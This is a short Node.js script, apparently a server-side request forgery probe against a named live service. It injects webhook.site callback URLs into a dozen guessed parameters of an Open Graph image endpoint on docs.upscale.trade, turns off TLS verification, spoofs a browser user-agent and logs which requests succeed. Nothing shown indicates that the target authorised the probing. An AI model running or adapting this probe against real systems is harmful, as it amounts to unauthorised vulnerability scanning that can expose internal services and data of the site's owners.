const https=require('https');
function req(url){return new Promise(res=>{const u=new URL(url);const r=https.request({hostname:u.hostname,port:443,path:u.pathname+u.search,headers:{'user-agent':'Mozilla/5.0','accept':'*/*'},rejectUnauthorized:false},x=>{let b='';x.on('data',d=>b+=d);x.on('end',()=>res({url,status:x.statusCode,ct:x.headers['content-type']||'',len:b.length}));});r.on('error',e=>res({url,status:'ERR',err:String(e).slice(0,90)}));r.setTimeout(15000,()=>{r.destroy();res({url,status:'TIMEOUT'})});r.end();});}
const WH='1eaa1093-526b-4f42-b4c7-7ff468a48690';
(async()=>{const out=[];const base='https://docs.upscale.trade/api/og?title=probe&description=probe';
 for(const p of ['image','logo','icon','avatar','cover','bg','background','src','url','imageUrl','font','fontUrl','img']){
  const r=await req(base+'&'+p+'='+encodeURIComponent('https://webhook.site/'+WH+'/'+p));out.push({p,status:r.status,ct:r.ct,len:r.len});await new Promise(z=>setTimeout(z,2200));}
 console.log('PLATFORM4 '+JSON.stringify(out));})();
